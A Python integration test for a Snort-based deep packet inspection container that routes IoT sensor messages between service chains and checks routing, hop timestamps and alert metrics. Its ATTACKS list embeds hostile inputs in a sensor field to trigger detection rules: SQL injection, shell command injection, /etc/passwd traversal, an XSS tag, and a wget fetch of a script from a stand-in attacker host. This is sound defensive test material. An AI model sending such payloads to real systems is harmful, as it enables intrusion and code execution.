#!/usr/bin/env python3
"""
Integration test of the DPI image. Runs in a container on the same Docker network as the
DPI container (host name DPI_HOST, default "dpi"), and also plays the next VNFs: it listens
on 9002 (Encryption) and 9004 (NAT).

It checks:
  1. DPI becomes Ready (Snort running and processing packets, workers alive)
  2. messages are routed by sfc_target: sfc1 -> port 9002, sfc2 -> port 9004, none lost
  3. every forwarded message carries a DPI hop entry with its timestamps and delay
  4. Snort, capturing live on the container interface, raises the expected alerts, and
     the forwarder turns them into vnf_dpi_alerts_total metrics per classification
     (the label is the classification text; "none" for rules without a classtype)

Environment: DPI_HOST, READY_TIMEOUT (s), SKIP_ALERT_CHECK=1 (skip check 4).
"""
import json
import os
import re
import socket
import sys
import threading
import time
import urllib.error
import urllib.request

DPI = os.environ.get("DPI_HOST", "dpi")
READY_TIMEOUT = int(os.environ.get("READY_TIMEOUT", "300"))
SKIP_ALERTS = os.environ.get("SKIP_ALERT_CHECK") == "1"

ATTACKS = [  # (classification TEXT as Snort writes it in alert_json, payload) - same strings as iot.rules
    ("Web Application Attack",                 "x' UNION SELECT password FROM users--"),
    ("Web Application Attack",                 "admin' OR '1'='1"),
    ("Web Application Attack",                 "sensor; DROP TABLE sensors;--"),
    ("Executable code was detected",           "/bin/sh -c id"),
    ("Attempted Administrator Privilege Gain", "$(whoami)"),
    ("Attempted Administrator Privilege Gain", "`id`"),
    ("Web Application Attack",                 "../../etc/passwd"),
    ("Web Application Attack",                 "<script>alert(1)</script>"),
    ("Attempted User Privilege Gain",          "wget http://evil.example/x.sh"),
]
REPEATS = 3
failures = []


def check(ok, text):
    print(("  PASS  " if ok else "  FAIL  ") + text)
    if not ok:
        failures.append(text)


def http_get(port, path):
    try:
        with urllib.request.urlopen(f"http://{DPI}:{port}{path}", timeout=3) as r:
            return r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()
    except Exception as e:
        return None, str(e)


def message(i, sfc, sensor_id=None):
    return json.dumps({
        "sensor_id": sensor_id or f"env-gw-01-a3f2-temperature-{i}",
        "name": "Environmental Temperature Sensor", "type": "temperature", "unit": "celsius",
        "value": 23.4, "timestamp": time.time(), "gateway_id": "gw-01", "sfc_target": sfc,
    }).encode()


class Receiver(threading.Thread):
    def __init__(self, port):
        super().__init__(daemon=True)
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 4 * 1024 * 1024)
        self.sock.bind(("0.0.0.0", port))
        self.sock.settimeout(0.5)
        self.messages, self.stop = [], False

    def run(self):
        while not self.stop:
            try:
                data, _ = self.sock.recvfrom(65535)
            except socket.timeout:
                continue
            self.messages.append(json.loads(data.decode()))


def alert_counts():
    status, body = http_get(8000, "/metrics")
    counts = {}
    for line in (body or "").splitlines():
        m = re.match(r"vnf_dpi_alerts_total\{([^}]*)\}\s+([0-9.eE+-]+)", line)
        if m:
            labels = dict(re.findall(r'(\w+)="([^"]*)"', m.group(1)))
            counts[labels.get("category", "?")] = counts.get(labels.get("category", "?"), 0) + float(m.group(2))
    return counts


print("== 1. DPI becomes Ready ==")
t0, last = time.time(), None
while True:
    status, body = http_get(8010, "/ready")
    if status == 200:
        break
    if body != last:
        print(f"  waiting: HTTP {status} {body[:80]}")
        last = body
    if time.time() - t0 > READY_TIMEOUT:
        check(False, f"DPI not Ready after {READY_TIMEOUT}s (last answer: {status} {body[:80]})")
        sys.exit(1)
    time.sleep(3)
check(True, f"DPI Ready after {time.time() - t0:.0f}s")

enc, nat = Receiver(9002), Receiver(9004)
enc.start()
nat.start()

print("== 2. send traffic ==")
tx = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
sent = {"sfc1": 0, "sfc2": 0}
sequence = 0
for i in range(300):                                   # ordinary messages
    sfc = "sfc1" if i % 3 else "sfc2"
    tx.sendto(message(i, sfc), (DPI, 9001))
    sent[sfc] += 1
    sequence += 1
    if i % 20 == 0:
        time.sleep(0.01)
for r in range(REPEATS):                               # malicious messages
    for k, (_, text) in enumerate(ATTACKS):
        sfc = "sfc1" if (r + k) % 2 else "sfc2"
        tx.sendto(message(1000 + r * 20 + k, sfc, sensor_id=text), (DPI, 9001))
        sent[sfc] += 1
        time.sleep(0.005)
print(f"  sent {sent['sfc1']} sfc1 + {sent['sfc2']} sfc2 messages")
time.sleep(4)
enc.stop = nat.stop = True

print("== 3. routing and per-hop timestamps ==")
check(len(enc.messages) == sent["sfc1"], f"sfc1 -> Encryption port: {len(enc.messages)} received, {sent['sfc1']} sent")
check(len(nat.messages) == sent["sfc2"], f"sfc2 -> NAT port: {len(nat.messages)} received, {sent['sfc2']} sent")
check(all(m["sfc_target"] == "sfc1" for m in enc.messages) and all(m["sfc_target"] == "sfc2" for m in nat.messages),
      "no message went to the wrong chain")
hops = [m["sfc_hops"][-1] for m in enc.messages + nat.messages]
check(all(h.get("vnf") == "dpi" and "recv_ts" in h and "send_ts" in h and h.get("processing_delay", -1) >= 0 for h in hops),
      "every forwarded message has a DPI hop entry (recv_ts, send_ts, processing_delay)")

print("== 4. Snort alerts, live capture ==")
if SKIP_ALERTS:
    print("  skipped (SKIP_ALERT_CHECK=1)")
else:
    expected = {}
    for cls, _ in ATTACKS:
        expected[cls] = expected.get(cls, 0) + REPEATS
    deadline, counts = time.time() + 30, {}
    while time.time() < deadline:
        counts = alert_counts()
        if all(counts.get(c, 0) >= n for c, n in expected.items()):
            break
        time.sleep(2)
    for cls, n in expected.items():
        check(counts.get(cls, 0) >= n, f"alerts for '{cls}': {counts.get(cls, 0):.0f} (expected at least {n})")
    extra = {c: v for c, v in counts.items() if c not in expected}
    print(f"  all categories seen: { {c: int(v) for c, v in counts.items()} }" + (f"  (extra: {extra})" if extra else ""))

status, body = http_get(8010, "/health")
check(status == 200, f"/health still 200 after the test (got {status} {body[:60]})")

print("RESULT: " + ("PASS" if not failures else f"FAIL ({len(failures)} checks)"))
sys.exit(1 if failures else 0)
